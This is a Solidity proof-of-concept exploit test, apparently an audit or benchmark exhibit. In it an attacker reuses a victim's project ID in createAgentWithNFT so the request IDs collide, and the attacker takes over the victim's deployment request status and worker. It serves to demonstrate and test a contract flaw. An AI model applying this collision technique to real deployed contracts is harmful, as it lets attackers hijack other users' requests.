// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9003_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        nft.mint(attacker, 1);

        // Victim creates a project and a deployment request
        bytes32 pid = keccak256("victimProject");
        vm.prank(victim);
        bytes32 victimReqId = blueprint.createProjectIDAndDeploymentRequest(pid, "victimProposal", "victimURL");
        require(victimReqId != bytes32(0), "victim request failed");

        // Attacker attempts to hijack the victim's request via createAgentWithNFT
        // using the same projectId and parameters (collision hypothesis)
        vm.prank(attacker);
        bytes32 attackReqId = blueprint.createAgentWithNFT(pid, "victimProposal", attacker, "victimURL", 1);

        // Assert the harmful outcome: attacker overwrote victim's request status
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(victimReqId);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "status not overwritten");
        assertEq(worker, attacker, "worker not attacker");
        assertEq(attackReqId, victimReqId, "requestID did not collide");
    }
}
